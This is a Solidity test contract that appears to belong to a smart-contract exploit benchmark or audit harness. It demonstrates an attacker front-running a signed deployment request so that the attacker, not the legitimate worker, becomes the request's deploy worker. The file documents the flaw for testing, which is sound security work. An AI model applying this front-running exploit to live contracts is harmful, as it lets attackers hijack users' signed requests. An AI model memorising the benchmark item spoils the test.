// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_446_L02_r1 is ExhibitHarness {
    address internal constant WORKER = address(0xB0B);
    address internal constant ATTACKER = address(0xBAD);
    uint256 internal constant USER_PK = 0xA11CE;

    function _createSignedRequest(bytes32 pid, string memory proposal, string memory url)
        private
        returns (bytes32 requestID)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(USER_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        requestID = blueprint.createProjectIDAndDeploymentRequestWithSig(pid, proposal, url, sig);
    }

    function _beforeProbe() private {
        bytes32 pid = keccak256("pid-before");
        bytes32 req = _createSignedRequest(pid, "proposal-before", "https://server");
        vm.prank(WORKER);
        bool ok = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, req)
        );
        assertTrue(ok, "legit worker pickup should succeed before attack");
    }

    function _attackAndAfterProbe() private {
        bytes32 pid = keccak256("pid-attack");
        bytes32 req = _createSignedRequest(pid, "proposal-attack", "https://server");

        // Attacker front-runs and picks up the issued request
        vm.prank(ATTACKER);
        bool accepted = blueprint.submitDeploymentRequest(pid, req);
        assertTrue(accepted, "attacker pickup should succeed");

        (, address deployWorker) = blueprint.requestDeploymentStatus(req);
        assertEq(deployWorker, ATTACKER, "attacker should be deploy worker");

        // Legitimate worker can no longer pick up the same request
        vm.prank(WORKER);
        bool ok = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, req)
        );
        assertFalse(ok, "legit worker pickup should revert after attacker");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_victim_signature", 1);

        _victim(vm.addr(USER_PK));
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        _beforeProbe();
        _attackAndAfterProbe();
    }
}
